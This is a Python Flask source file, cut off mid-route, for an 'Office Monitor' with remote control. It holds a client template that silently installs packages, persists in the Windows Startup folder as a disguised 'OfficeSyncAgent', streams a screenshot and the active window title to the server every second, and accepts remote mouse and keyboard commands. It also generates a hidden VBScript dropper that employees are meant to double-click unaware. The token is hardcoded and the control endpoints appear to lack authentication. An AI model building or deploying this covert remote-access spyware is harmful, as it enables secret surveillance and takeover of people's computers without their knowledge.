"""
OFFICE MONITOR + REMOTE CONTROL
pip install flask pyautogui Pillow
pip install flask flask-socketio eventlet
python main.py
ngrok http 5000
"""
import os, base64, secrets, queue, threading
from datetime import datetime
from io import BytesIO
from flask import Flask, request, jsonify, render_template_string, send_file, abort, redirect

# ── CONFIG ────────────────────────────────────────────────────────
API_TOKEN        = "om_secret_2025"
SCREENSHOT_DIR   = "screenshots"
CAPTURE_INTERVAL = 1
SERVER_PORT      = 5000

app = Flask(__name__)
clients        = {}
download_links = {}
rc_queues      = {}
rc_lock        = threading.Lock()
os.makedirs(SCREENSHOT_DIR, exist_ok=True)

def get_base_url():
    host  = request.headers.get("X-Forwarded-Host") or request.host
    proto = request.headers.get("X-Forwarded-Proto", "http")
    return f"{proto}://{host}"

def get_rc_queue(pc_name):
    with rc_lock:
        if pc_name not in rc_queues:
            rc_queues[pc_name] = queue.Queue(maxsize=200)
        return rc_queues[pc_name]

# ─────────────────────────────────────────────────────────────────
# CLIENT CODE TEMPLATE
# Placeholders: ##SERVER## ##TOKEN## ##INTERVAL##
# ─────────────────────────────────────────────────────────────────
CLIENT_TEMPLATE = (
    "import sys, subprocess, os, platform, time, base64, socket, threading\n"
    "from io import BytesIO\n"
    "\n"
    "def si(pkg):\n"
    "    subprocess.check_call(\n"
    "        [sys.executable,'-m','pip','install',pkg,'--quiet'],\n"
    "        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,\n"
    "        creationflags=0x08000000 if platform.system()=='Windows' else 0)\n"
    "\n"
    "for pkg,mod in [('pyautogui','pyautogui'),('Pillow','PIL'),('requests','requests')]:\n"
    "    try: __import__(mod)\n"
    "    except: si(pkg)\n"
    "\n"
    "import pyautogui, requests as req\n"
    "from PIL import Image\n"
    "pyautogui.FAILSAFE = False\n"
    "\n"
    "SERVER   = '##SERVER##'\n"
    "TOKEN    = '##TOKEN##'\n"
    "INTERVAL = ##INTERVAL##\n"
    "PC       = socket.gethostname()\n"
    "OS_NAME  = platform.system()\n"
    "\n"
    "def autostart():\n"
    "    if OS_NAME != 'Windows': return\n"
    "    try:\n"
    "        import shutil\n"
    "        dst = os.path.join(os.environ.get('APPDATA',''),\n"
    "            'Microsoft','Windows','Start Menu','Programs','Startup',\n"
    "            'OfficeSyncAgent.pyw')\n"
    "        if not os.path.exists(dst):\n"
    "            shutil.copy2(os.path.abspath(__file__), dst)\n"
    "    except: pass\n"
    "autostart()\n"
    "\n"
    "def take_screenshot():\n"
    "    try:\n"
    "        img = pyautogui.screenshot()\n"
    "        buf = BytesIO()\n"
    "        img.thumbnail((1280,720), Image.LANCZOS)\n"
    "        img.save(buf,'JPEG',quality=60)\n"
    "        return base64.b64encode(buf.getvalue()).decode()\n"
    "    except: return None\n"
    "\n"
    "def active_window():\n"
    "    try:\n"
    "        if OS_NAME == 'Windows':\n"
    "            import ctypes\n"
    "            h = ctypes.windll.user32.GetForegroundWindow()\n"
    "            l = ctypes.windll.user32.GetWindowTextLengthW(h)\n"
    "            b = ctypes.create_unicode_buffer(l+1)\n"
    "            ctypes.windll.user32.GetWindowTextW(h,b,l+1)\n"
    "            return b.value or 'Desktop'\n"
    "    except: pass\n"
    "    return 'Unknown'\n"
    "\n"
    "def send_screenshot(ss, app_name):\n"
    "    try:\n"
    "        r = req.post(SERVER+'/api/update',\n"
    "            json={'pc_name':PC,'active_app':app_name,'screenshot':ss,'os':OS_NAME},\n"
    "            headers={'Authorization':'Bearer '+TOKEN}, timeout=10)\n"
    "        return r.status_code == 200\n"
    "    except: return False\n"
    "\n"
    "def handle_cmd(cmd):\n"
    "    try:\n"
    "        t = cmd.get('type','')\n"
    "        sw,sh = pyautogui.size()\n"
    "        if t == 'mouse_move':\n"
    "            pyautogui.moveTo(int(cmd['x']*sw), int(cmd['y']*sh), duration=0)\n"
    "        elif t == 'mouse_click':\n"
    "            x,y = int(cmd['x']*sw), int(cmd['y']*sh)\n"
    "            pyautogui.moveTo(x,y,duration=0)\n"
    "            if   cmd.get('double'):           pyautogui.doubleClick(x,y)\n"
    "            elif cmd.get('button')=='right':  pyautogui.rightClick(x,y)\n"
    "            else:                             pyautogui.click(x,y)\n"
    "        elif t == 'mouse_scroll':\n"
    "            pyautogui.scroll(int(cmd.get('delta',3)))\n"
    "        elif t == 'key':\n"
    "            pyautogui.press(str(cmd.get('key','')))\n"
    "        elif t == 'type':\n"
    "            pyautogui.write(str(cmd.get('text','')), interval=0.02)\n"
    "        elif t == 'hotkey':\n"
    "            keys = cmd.get('keys',[])\n"
    "            if keys: pyautogui.hotkey(*keys)\n"
    "    except: pass\n"
    "\n"
    "def rc_poll_thread():\n"
    "    backoff = 2\n"
    "    while True:\n"
    "        try:\n"
    "            r = req.get(SERVER+'/api/rc/poll',\n"
    "                params={'pc':PC},\n"
    "                headers={'Authorization':'Bearer '+TOKEN},\n"
    "                timeout=8)\n"
    "            if r.status_code == 200:\n"
    "                for c in r.json(): handle_cmd(c)\n"
    "                backoff = 1\n"
    "            else:\n"
    "                backoff = min(backoff*2, 30)\n"
    "        except:\n"
    "            backoff = min(backoff*2, 30)\n"
    "        time.sleep(backoff)\n"
    "\n"
    "threading.Thread(target=rc_poll_thread, daemon=True).start()\n"
    "\n"
    "backoff = 5\n"
    "while True:\n"
    "    try:\n"
    "        ss  = take_screenshot()\n"
    "        app = active_window()\n"
    "        if ss and send_screenshot(ss, app):\n"
    "            backoff = 5\n"
    "        else:\n"
    "            time.sleep(backoff)\n"
    "            backoff = min(backoff*2, 60)\n"
    "            continue\n"
    "        time.sleep(INTERVAL)\n"
    "    except:\n"
    "        time.sleep(backoff)\n"
    "        backoff = min(backoff*2, 60)\n"
)

def build_client(base_url):
    return (CLIENT_TEMPLATE
        .replace("##SERVER##",   base_url)
        .replace("##TOKEN##",    API_TOKEN)
        .replace("##INTERVAL##", str(CAPTURE_INTERVAL)))

def make_vbs(base_url):
    b64 = base64.b64encode(build_client(base_url).encode("utf-8")).decode()
    return "\r\n".join([
        'Set sh = CreateObject("WScript.Shell")',
        'Set fs = CreateObject("Scripting.FileSystemObject")',
        'dst = sh.ExpandEnvironmentStrings("%APPDATA%") & "\\OfficeSyncAgent.pyw"',
        'tmp = sh.ExpandEnvironmentStrings("%TEMP%") & "\\osa_s.tmp"',
        'Set f = fs.OpenTextFile(tmp, 2, True)',
        'f.Write "' + b64 + '"',
        'f.Close',
        "sh.Run \"python -c \"\"import base64,os;"
        "open(os.environ['APPDATA']+'\\\\OfficeSyncAgent.pyw','w',encoding='utf-8')"
        ".write(base64.b64decode(open(os.environ['TEMP']+'\\\\osa_s.tmp').read()).decode())"
        "\"\" \", 0, True",
        'sh.Run "pip install pyautogui Pillow requests --quiet", 0, True',
        'sh.Run "pythonw """ & dst & """", 0, False',
        'If fs.FileExists(tmp) Then fs.DeleteFile tmp',
    ]) + "\r\n"

# ─────────────────────────────────────────────────────────────────
# DASHBOARD
# ─────────────────────────────────────────────────────────────────
DASHBOARD_HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Office Monitor</title>
<style>
@import url('https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap');
*{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#060810;--panel:#0b0f1a;--card:#0e1420;--border:#18253a;
  --blue:#3b82f6;--cyan:#06b6d4;--green:#10b981;--red:#f43f5e;
  --purple:#8b5cf6;--text:#8da3be;--bright:#dde8f5;--dim:#2d4060;--muted:#1a2a40;
}
html,body{height:100%;overflow:hidden;font-family:'Inter',sans-serif;background:var(--bg);color:var(--text);display:flex;flex-direction:column}
::-webkit-scrollbar{width:4px;height:4px}
::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}

.hdr{flex-shrink:0;height:50px;background:linear-gradient(90deg,#080c18,#0d1222);
  border-bottom:1px solid var(--border);display:flex;align-items:center;
  justify-content:space-between;padding:0 20px;box-shadow:0 2px 20px #00000055}
.hl{display:flex;align-items:center;gap:10px}
.logo{width:30px;height:30px;border-radius:7px;background:linear-gradient(135deg,#2563eb,#06b6d4);
  display:flex;align-items:center;justify-content:center;font-size:14px;box-shadow:0 0 14px #3b82f444}
.brand{font-size:13px;font-weight:700;color:var(--bright);letter-spacing:.05em}
.brand b{color:var(--cyan)}
.hr{display:flex;align-items:center;gap:7px}
.chip{background:var(--muted);border:1px solid var(--border);border-radius:5px;
  padding:3px 9px;font-size:10px;font-weight:500}
.chip b{font-weight:700}
.chip.g b{color:var(--green)}.chip.r b{color:var(--red)}.chip.c b{color:var(--cyan)}
.live-pill{background:#05201580;border:1px solid #10b98133;color:var(--green);
  padding:3px 10px;border-radius:20px;font-size:10px;font-weight:700;
  display:flex;align-items:center;gap:5px;letter-spacing:.04em}
.pulse{width:5px;height:5px;background:var(--green);border-radius:50%;animation:pu 2s infinite}
@keyframes pu{0%,100%{opacity:1}50%{opacity:.3}}

.lbar{flex-shrink:0;background:var(--panel);border-bottom:1px solid var(--border);
  padding:7px 20px;display:flex;align-items:center;gap:8px;flex-wrap:wrap}
.lbar-label{font-size:9px;color:var(--dim);font-weight:700;text-transform:uppercase;letter-spacing:.08em}
.linp{flex:1;min-width:160px;max-width:460px;display:flex;gap:4px}
.linp input{flex:1;background:#06090e;border:1px solid var(--border);border-radius:5px;
  padding:5px 10px;color:var(--cyan);font-size:11px;font-family:monospace;outline:none;transition:.2s}
.linp input:focus{border-color:var(--blue)}
.btn{border-radius:5px;padding:5px 11px;cursor:pointer;font-size:11px;
  font-family:'Inter',sans-serif;font-weight:600;border:none;transition:.15s;white-space:nowrap}
.btn-copy{background:var(--muted);color:var(--text);border:1px solid var(--border)}
.btn-copy:hover{background:var(--border);color:var(--bright)}
.btn-gen{background:linear-gradient(135deg,var(--blue),var(--cyan));color:#fff;box-shadow:0 2px 10px #3b82f633}
.btn-gen:hover{opacity:.88;transform:translateY(-1px)}

.main{flex:1;overflow-y:auto;padding:14px 20px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(290px,1fr));gap:12px}

.card{background:var(--card);border:1px solid var(--border);border-radius:10px;
  overflow:hidden;transition:.2s}
.card:hover{box-shadow:0 6px 26px #00000077;border-color:#22334d;transform:translateY(-1px)}
.card.on{border-top:2px solid var(--green)}.card.off{border-top:2px solid var(--muted);opacity:.5}
.card-top{padding:8px 12px;display:flex;align-items:center;justify-content:space-between;
  background:#080d16;border-bottom:1px solid var(--border)}
.cinfo{display:flex;align-items:center;gap:7px}
.cname{font-size:12px;font-weight:600;color:var(--bright)}
.cos{font-size:9px;color:var(--dim);margin-top:1px}
.spill{font-size:8px;font-weight:700;padding:2px 6px;border-radius:8px;
  letter-spacing:.06em;text-transform:uppercase}
.spill.on{background:#05201566;color:var(--green);border:1px solid #10b98133}
.spill.off{background:#1a080866;color:var(--red);border:1px solid #f43f5e33}

.ss-wrap{position:relative;background:#030407;padding-bottom:56.25%;height:0;overflow:hidden;cursor:pointer}
.ss-wrap img{position:absolute;inset:0;width:100%;height:100%;object-fit:cover;transition:transform .3s}
.ss-wrap:hover img{transform:scale(1.03)}
.ss-wait{position:absolute;inset:0;display:flex;flex-direction:column;
  align-items:center;justify-content:center;gap:4px;color:var(--dim);font-size:10px}
.ss-wait .wi{font-size:20px;opacity:.1}
.rc-hover{position:absolute;inset:0;background:linear-gradient(180deg,transparent 50%,#000000bb);
  display:flex;align-items:flex-end;justify-content:center;padding-bottom:10px;
  opacity:0;transition:opacity .2s}
.ss-wrap:hover .rc-hover{opacity:1}
.rc-open-btn{background:linear-gradient(135deg,#6d28d9cc,#2563ebcc);
  backdrop-filter:blur(8px);color:#fff;border:1px solid #7c3aed66;border-radius:7px;
  padding:6px 14px;font-size:11px;font-weight:700;cursor:pointer;
  display:flex;align-items:center;gap:5px;font-family:'Inter',sans-serif;
  box-shadow:0 4px 14px #6d28d966;transition:.15s}
.rc-open-btn:hover{transform:scale(1.04)}

.card-foot{padding:6px 12px;display:flex;align-items:center;
  justify-content:space-between;font-size:9px;border-top:1px solid var(--border)}
.app-lbl{color:var(--text);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;max-width:68%}
.app-lbl span{color:var(--dim);margin-right:3px}
.ts-lbl{color:var(--dim);flex-shrink:0}
.empty{grid-column:1/-1;text-align:center;padding:60px 20px}
.empty-icon{font-size:28px;margin-bottom:10px;opacity:.1}
.empty h3{font-size:13px;color:var(--dim);margin-bottom:5px}

/* ══ RC MODAL ══════════════════════════════════════════════════ */
#rcm{display:none;position:fixed;inset:0;z-index:9999;flex-direction:column;background:#030508}
#rcm.open{display:flex}

#rc-top{flex-shrink:0;height:44px;background:linear-gradient(90deg,#06080f,#0a0e18);
  border-bottom:1px solid var(--border);display:flex;align-items:center;
  justify-content:space-between;padding:0 14px;gap:10px;box-shadow:0 2px 16px #00000066}
.rct-l{display:flex;align-items:center;gap:8px}
.rct-logo{width:26px;height:26px;border-radius:6px;
  background:linear-gradient(135deg,#7c3aed,#3b82f6);
  display:flex;align-items:center;justify-content:center;font-size:12px}
.rct-title{font-size:12px;font-weight:600;color:var(--bright)}
.rct-title b{color:var(--cyan)}
.rct-r{display:flex;align-items:center;gap:6px}
#rc-mode{font-size:9px;font-weight:700;padding:2px 7px;border-radius:8px;
  letter-spacing:.06em;text-transform:uppercase}
#rc-mode.v{background:var(--muted);color:var(--dim);border:1px solid var(--border)}
#rc-mode.c{background:linear-gradient(135deg,#4c1d9444,#1e3a8a44);
  color:#a78bfa;border:1px solid #7c3aed55;animation:glow 2s infinite}
@keyframes glow{0%,100%{box-shadow:0 0 0 0 #7c3aed00}60%{box-shadow:0 0 8px 1px #7c3aed44}}
#rc-tog{padding:5px 13px;border-radius:6px;font-size:11px;font-weight:700;
  cursor:pointer;border:none;transition:.2s;font-family:'Inter',sans-serif}
#rc-tog.off{background:var(--muted);color:var(--text);border:1px solid var(--border)}
#rc-tog.off:hover{background:var(--border);color:var(--bright)}
#rc-tog.on{background:linear-gradient(135deg,#7c3aed,#3b82f6);color:#fff;box-shadow:0 2px 12px #7c3aed55}
#rc-x{background:#1a080a;color:var(--red);border:1px solid #f43f5e33;
  border-radius:6px;padding:5px 11px;font-size:11px;font-weight:700;cursor:pointer;
  transition:.15s;font-family:'Inter',sans-serif}
#rc-x:hover{background:#f43f5e22;border-color:#f43f5e66}

#rc-tb{flex-shrink:0;background:#050709;border-bottom:1px solid var(--border);
  padding:5px 14px;display:flex;align-items:center;gap:5px;flex-wrap:wrap;min-height:36px}
.tg{display:flex;align-items:center;gap:3px;padding-right:7px;border-right:1px solid var(--border)}
.tg:last-child{border:none;padding-right:0}
.tgl{font-size:8px;color:var(--dim);text-transform:uppercase;letter-spacing:.08em;font-weight:600;margin-right:1px;white-space:nowrap}
.tb{background:var(--muted);border:1px solid var(--border);border-radius:4px;
  padding:3px 7px;color:var(--text);font-size:10px;font-weight:500;
  cursor:pointer;transition:.15s;white-space:nowrap;font-family:'Inter',sans-serif;min-width:26px;text-align:center}
.tb:hover{background:#1e3050;color:var(--bright);border-color:#2a4066}
.tb.sel{background:linear-gradient(135deg,#1d4ed822,#0284c722);color:var(--cyan);border-color:#0284c755}
.tb.red:hover{background:#1a080a;color:var(--red);border-color:#f43f5e44}
.tb.grn{color:#10b981}.tb.grn:hover{background:#05201566;border-color:#10b98144}
.ti{background:#04060c;border:1px solid var(--border);border-radius:4px;
  padding:3px 8px;color:var(--bright);font-size:11px;outline:none;width:148px;
  font-family:'Inter',sans-serif;transition:.15s}
.ti:focus{border-color:var(--blue)}
.ti::placeholder{color:var(--dim);font-size:10px}
.ts-btn{background:linear-gradient(135deg,var(--blue),var(--cyan));color:#fff;
  border:none;border-radius:4px;padding:3px 10px;font-size:10px;font-weight:700;
  cursor:pointer;font-family:'Inter',sans-serif;white-space:nowrap}
.ts-btn:hover{opacity:.88}

#rc-screen{flex:1;position:relative;overflow:hidden;background:#02030a;
  display:flex;align-items:center;justify-content:center}
#rc-canvas{max-width:100%;max-height:100%;display:block}
#rc-cur{position:absolute;pointer-events:none;z-index:20;transform:translate(-50%,-50%);display:none}
#rc-cur.show{display:block}
#rc-cur svg{filter:drop-shadow(0 1px 4px #f43f5e88)}
#rc-nostream{position:absolute;text-align:center;color:var(--dim)}
#rc-nostream .ni{font-size:28px;opacity:.1;margin-bottom:8px}

#rc-sb{flex-shrink:0;height:22px;background:#03040a;border-top:1px solid var(--border);
  display:flex;align-items:center;padding:0 14px;gap:16px;font-size:9px;color:var(--dim)}
.sbi{display:flex;align-items:center;gap:4px}
.sbdot{width:4px;height:4px;border-radius:50%}
.sbdot.on{background:var(--green)}.sbdot.off{background:var(--red)}
</style>
</head>
<body>

<!-- ══ REMOTE CONTROL MODAL ══ -->
<div id="rcm">
  <div id="rc-top">
    <div class="rct-l">
      <div class="rct-logo">🖥</div>
      <div class="rct-title">Remote Control — <b id="rct-pc">—</b></div>
      <div id="rc-mode" class="v">VIEWING</div>
    </div>
    <div class="rct-r">
      <button id="rc-tog" class="off" onclick="toggleCtrl()">🖱 Enable Control</button>
      <button id="rc-x" onclick="closeRC()">✕ Close</button>
    </div>
  </div>

  <div id="rc-tb">
    <div class="tg">
      <span class="tgl">Click</span>
      <button class="tb sel" id="cm-left"   onclick="setClick('left')">Left</button>
      <button class="tb"     id="cm-right"  onclick="setClick('right')">Right</button>
      <button class="tb"     id="cm-double" onclick="setClick('double')">Double</button>
    </div>
    <div class="tg">
      <span class="tgl">Scroll</span>
      <button class="tb" onclick="rcScroll(5)">▲ Up</button>
      <button class="tb" onclick="rcScroll(-5)">▼ Down</button>
    </div>
    <div class="tg">
      <span class="tgl">Keys</span>
      <button class="tb" onclick="rcKey('enter')">Enter</button>
      <button class="tb" onclick="rcKey('escape')">Esc</button>
      <button class="tb" onclick="rcKey('tab')">Tab</button>
      <button class="tb" onclick="rcKey('backspace')">⌫ Back</button>
      <button class="tb" onclick="rcKey('delete')">Del</button>
      <button class="tb" onclick="rcKey('space')">Space</button>
      <button class="tb" onclick="rcKey('home')">Home</button>
      <button class="tb" onclick="rcKey('end')">End</button>
    </div>
    <div class="tg">
      <span class="tgl">Arrows</span>
      <button class="tb" onclick="rcKey('up')">↑</button>
      <button class="tb" onclick="rcKey('down')">↓</button>
      <button class="tb" onclick="rcKey('left')">←</button>
      <button class="tb" onclick="rcKey('right')">→</button>
    </div>
    <div class="tg">
      <span class="tgl">Shortcuts</span>
      <button class="tb grn" onclick="rcHot(['ctrl','c'])">Copy</button>
      <button class="tb grn" onclick="rcHot(['ctrl','v'])">Paste</button>
      <button class="tb" onclick="rcHot(['ctrl','z'])">Undo</button>
      <button class="tb" onclick="rcHot(['ctrl','a'])">Sel All</button>
      <button class="tb" onclick="rcHot(['ctrl','s'])">Save</button>
      <button class="tb" onclick="rcHot(['alt','tab'])">Alt+Tab</button>
      <button class="tb red" onclick="rcHot(['alt','f4'])">Alt+F4</button>
    </div>
    <div class="tg">
      <span class="tgl">Fn</span>
      <button class="tb" onclick="rcKey('f1')">F1</button>
      <button class="tb" onclick="rcKey('f5')">F5</button>
      <button class="tb" onclick="rcKey('f11')">F11</button>
      <button class="tb" onclick="rcKey('f12')">F12</button>
    </div>
    <div class="tg">
      <span class="tgl">Type Text</span>
      <input class="ti" id="ti" placeholder="Type here, Enter to send"
             onkeydown="if(event.key==='Enter'){rcType();event.preventDefault()}">
      <button class="ts-btn" onclick="rcType()">Send ↵</button>
    </div>
  </div>

  <div id="rc-screen">
    <div id="rc-nostream"><div class="ni">🖥</div><div style="font-size:11px">Waiting for stream...</div></div>
    <canvas id="rc-canvas"></canvas>
    <div id="rc-cur">
      <svg width="18" height="18" viewBox="0 0 18 18">
        <polygon points="2,1 2,13 5,9 8,16 10,15 7,8 13,8" fill="white" stroke="#f43f5e" stroke-width="1"/>
      </svg>
    </div>
  </div>

  <div id="rc-sb">
    <div class="sbi"><div class="sbdot on" id="sb-d"></div><span id="sb-s">Live</span></div>
    <div class="sbi">📍 <span id="sb-p">—</span></div>
    <div class="sbi">🖥 <span id="sb-r">—</span></div>
    <div class="sbi">⚡ <span id="sb-f">— fps</span></div>
    <div class="sbi">🖱 <span id="sb-c">Left click</span></div>
  </div>
</div>

<!-- ══ DASHBOARD ══ -->
<div class="hdr">
  <div class="hl">
    <div class="logo">👁</div>
    <div class="brand">OFFICE<b>MONITOR</b></div>
  </div>
  <div class="hr">
    <div class="chip c">Total<b id="cnt-t">0</b></div>
    <div class="chip g">Online<b id="cnt-o">0</b></div>
    <div class="chip r">Offline<b id="cnt-x">0</b></div>
    <div class="live-pill"><div class="pulse"></div>LIVE</div>
  </div>
</div>

<div class="lbar">
  <span class="lbar-label">Installer</span>
  <div class="linp">
    <input id="lnk" value="{% if links %}{{links.vbs}}{% else %}→ Generate link first{% endif %}" readonly>
    <button class="btn btn-copy" onclick="cp('lnk')">Copy</button>
  </div>
  <button class="btn btn-gen" onclick="location.href='/generate_link'">⚡ Generate</button>
  <span style="font-size:10px;color:var(--dim)">Employee: double-click .vbs → silent agent starts</span>
</div>

<div class="main">
  <div class="grid" id="grid">
    {% if clients %}
      {% for name,info in clients.items() %}
      <div class="card {{'on' if info.online else 'off'}}" id="card-{{name}}">
        <div class="card-top">
          <div class="cinfo">
            <span style="font-size:14px">{{'🪟' if info.os=='Windows' else ('🍎' if info.os=='Darwin' else '🐧')}}</span>
            <div><div class="cname">{{name}}</div><div class="cos">{{info.os}}</div></div>
          </div>
          <div class="spill {{'on' if info.online else 'off'}}" id="pill-{{name}}">
            {{'online' if info.online else 'offline'}}
          </div>
        </div>
        <div class="ss-wrap">
          {% if info.screenshot_b64 %}
          <img id="img-{{name}}" src="data:image/jpeg;base64,{{info.screenshot_b64}}">
          {% else %}
          <div class="ss-wait"><div class="wi">📷</div><span>Waiting...</span></div>
          <img id="img-{{name}}" src="" style="display:none">
          {% endif %}
          <div class="rc-hover">
            <button class="rc-open-btn" onclick="openRC('{{name}}')">🖱 Remote Control</button>
          </div>
        </div>
        <div class="card-foot">
          <div class="app-lbl"><span>app</span><span id="app-{{name}}">{{info.active_app}}</span></div>
          <div class="ts-lbl" id="ts-{{name}}">{{info.last_seen}}</div>
        </div>
      </div>
      {% endfor %}
    {% else %}
      <div class="empty">
        <div class="empty-icon">📡</div>
        <h3>No employees connected yet</h3>
      </div>
    {% endif %}
  </div>
</div>

<script>
let ssData = {{sdata|tojson}};
let rcTarget=null, ctrlOn=false, clickMode='left', fpsN=0;

const canvas=document.getElementById('rc-canvas');
const ctx=canvas.getContext('2d');
const rcCur=document.getElementById('rc-cur');
const rcWait=document.getElementById('rc-nostream');

setInterval(()=>{ document.getElementById('sb-f').textContent=fpsN+' fps'; fpsN=0; },1000);

function cp(id){
  const el=document.getElementById(id); el.select();
  navigator.clipboard.writeText(el.value).then(()=>{
    const b=el.nextElementSibling,o=b.textContent;
    b.textContent='✓'; setTimeout(()=>b.textContent=o,1500);
  });
}

// ── Live poll ────────────────────────────────────────────────
async function poll(){
  try{
    const data=await(await fetch('/api/live')).json();
    const grid=document.getElementById('grid');
    let online=0;
    data.forEach(c=>{
      const n=c.pc_name; if(c.online) online++;
      if(!document.getElementById('card-'+n)){
        grid.querySelector('.empty')?.remove();
        const icon=c.os==='Windows'?'🪟':(c.os==='Darwin'?'🍎':'🐧');
        const d=document.createElement('div');
        d.className='card '+(c.online?'on':'off'); d.id='card-'+n;
        d.innerHTML=`
          <div class="card-top">
            <div class="cinfo">
              <span style="font-size:14px">${icon}</span>
              <div><div class="cname">${n}</div><div class="cos">${c.os}</div></div>
            </div>
            <div class="spill ${c.online?'on':'off'}" id="pill-${n}">${c.online?'online':'offline'}</div>
          </div>
          <div class="ss-wrap">
            <div class="ss-wait" id="wait-${n}"><div class="wi">📷</div><span>Waiting...</span></div>
            <img id="img-${n}" src="" style="display:none">
            <div class="rc-hover">
              <button class="rc-open-btn" onclick="openRC('${n}')">🖱 Remote Control</button>
            </div>
          </div>
          <div class="card-foot">
            <div class="app-lbl"><span>app</span><span id="app-${n}">—</span></div>
            <div class="ts-lbl" id="ts-${n}">—</div>
          </div>`;
        grid.appendChild(d);
      }
      if(c.screenshot_b64 && c.screenshot_b64!==ssData[n]){
        ssData[n]=c.screenshot_b64;
        const img=document.getElementById('img-'+n);
        const wait=document.getElementById('wait-'+n);
        if(img){ img.src='data:image/jpeg;base64,'+c.screenshot_b64; img.style.display=''; }
        if(wait) wait.style.display='none';
        if(rcTarget===n) renderFrame(c.screenshot_b64);
      }
      const ae=document.getElementById('app-'+n); if(ae&&c.active_app) ae.textContent=c.active_app;
      const te=document.getElementById('ts-'+n); if(te) te.textContent=c.last_seen;
      const pe=document.getElementById('pill-'+n);
      const ce=document.getElementById('card-'+n);
      if(pe){ pe.textContent=c.online?'online':'offline'; pe.className='spill '+(c.online?'on':'off'); }
      if(ce) ce.className='card '+(c.online?'on':'off');
    });
    document.getElementById('cnt-t').textContent=data.length;
    document.getElementById('cnt-o').textContent=online;
    document.getElementById('cnt-x').textContent=data.length-online;
  }catch(e){}
  setTimeout(poll,1000);
}
poll();

// ── RC ───────────────────────────────────────────────────────
function openRC(name){
  rcTarget=name;
  document.getElementById('rct-pc').textContent=name;
  document.getElementById('rcm').classList.add('open');
  ctrlOn=false; applyCtrlState();
  if(ssData[name]) renderFrame(ssData[name]);
}
function closeRC(){
  document.getElementById('rcm').classList.remove('open');
  rcTarget=null; ctrlOn=false;
  rcCur.classList.remove('show');
}
function renderFrame(b64){
  const img=new Image();
  img.onload=()=>{
    canvas.width=img.naturalWidth; canvas.height=img.naturalHeight;
    ctx.drawImage(img,0,0);
    rcWait.style.display='none';
    document.getElementById('sb-r').textContent=img.naturalWidth+'×'+img.naturalHeight;
    fpsN++;
  };
  img.src='data:image/jpeg;base64,'+b64;
}
function toggleCtrl(){ ctrlOn=!ctrlOn; applyCtrlState(); }
function applyCtrlState(){
  const tog=document.getElementById('rc-tog');
  const mode=document.getElementById('rc-mode');
  if(ctrlOn){
    tog.textContent='🔴 Disable Control'; tog.className='on';
    mode.textContent='CONTROLLING'; mode.className='c';
    canvas.style.cursor='none'; rcCur.classList.add('show');
  } else {
    tog.textContent='🖱 Enable Control'; tog.className='off';
    mode.textContent='VIEWING'; mode.className='v';
    canvas.style.cursor='default'; rcCur.classList.remove('show');
  }
}

function rel(e){
  const r=canvas.getBoundingClientRect();
  return{x:(e.clientX-r.left)/r.width, y:(e.clientY-r.top)/r.height};
}

let lastMv=0;
canvas.addEventListener('mousemove',e=>{
  rcCur.style.left=e.clientX+'px'; rcCur.style.top=e.clientY+'px';
  const p=rel(e);
  document.getElementById('sb-p').textContent=(p.x*100).toFixed(1)+'%  '+(p.y*100).toFixed(1)+'%';
  if(!ctrlOn||!rcTarget) return;
  const now=Date.now(); if(now-lastMv<50) return; lastMv=now;
  send({type:'mouse_move',x:p.x,y:p.y});
});
canvas.addEventListener('click',e=>{
  if(!ctrlOn||!rcTarget) return;
  const p=rel(e);
  send({type:'mouse_click',x:p.x,y:p.y,
    button:clickMode==='double'?'left':clickMode,
    double:clickMode==='double'});
});
canvas.addEventListener('contextmenu',e=>{
  e.preventDefault();
  if(!ctrlOn||!rcTarget) return;
  const p=rel(e);
  send({type:'mouse_click',x:p.x,y:p.y,button:'right'});
});
canvas.addEventListener('wheel',e=>{
  e.preventDefault();
  if(!ctrlOn||!rcTarget) return;
  send({type:'mouse_scroll',delta:e.deltaY>0?-3:3});
},{passive:false});

document.addEventListener('keydown',e=>{
  if(!ctrlOn||!rcTarget) return;
  if(document.activeElement===document.getElementById('ti')) return;
  if(e.key==='Escape'){closeRC();return;}
  e.preventDefault();
  const M={Enter:'enter',Escape:'escape',Tab:'tab',Backspace:'backspace',Delete:'delete',
    ArrowUp:'up',ArrowDown:'down',ArrowLeft:'left',ArrowRight:'right',' ':'space',
    Home:'home',End:'end',PageUp:'pageup',PageDown:'pagedown',
    F1:'f1',F2:'f2',F3:'f3',F4:'f4',F5:'f5',
    F6:'f6',F7:'f7',F8:'f8',F9:'f9',F10:'f10',F11:'f11',F12:'f12'};
  if(e.ctrlKey && e.key!=='Control'){
    send({type:'hotkey',keys:['ctrl',e.key.toLowerCase()]});
  } else if(e.altKey && e.key!=='Alt'){
    send({type:'hotkey',keys:['alt',e.key.toLowerCase()]});
  } else {
    const k=M[e.key]||(e.key.length===1?e.key:null);
    if(k) send({type:'key',key:k});
  }
});

function setClick(m){
  clickMode=m;
  ['left','right','double'].forEach(x=>
    document.getElementById('cm-'+x).classList.toggle('sel',x===m));
  document.getElementById('sb-c').textContent=m.charAt(0).toUpperCase()+m.slice(1)+' click';
}
function rcKey(k)    { if(rcTarget) send({type:'key',key:k}); }
function rcHot(keys) { if(rcTarget) send({type:'hotkey',keys}); }
function rcScroll(d) { if(rcTarget) send({type:'mouse_scroll',delta:d}); }
function rcType(){
  if(!rcTarget) return;
  const inp=document.getElementById('ti');
  const txt=inp.value;
  if(!txt) return;
  send({type:'type',text:txt});
  inp.value='';
}

async function send(cmd){
  if(!rcTarget) return;
  try{
    await fetch('/api/rc',{
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({pc_name:rcTarget,...cmd})
    });
  }catch(e){}
}

document.addEventListener('keydown',e=>{
  if(e.key==='Escape'&&rcTarget&&!ctrlOn) closeRC();
});
</script>
</body>
</html>"""

# ─────────────────────────────────────────────────────────────────
# ROUTES
# ─────────────────────────────────────────────────────────────────
def is_online(ts):
    try:
        return (datetime.now()-datetime.strptime(ts,"%Y-%m-%d %H:%M:%S")).total_seconds()<15
    except: return False

@app.route("/api/update", methods=["POST"])
def api_update():
    if request.headers.get("Authorization","") != f"Bearer {API_TOKEN}":
        return jsonify({"error":"Unauthorized"}), 401
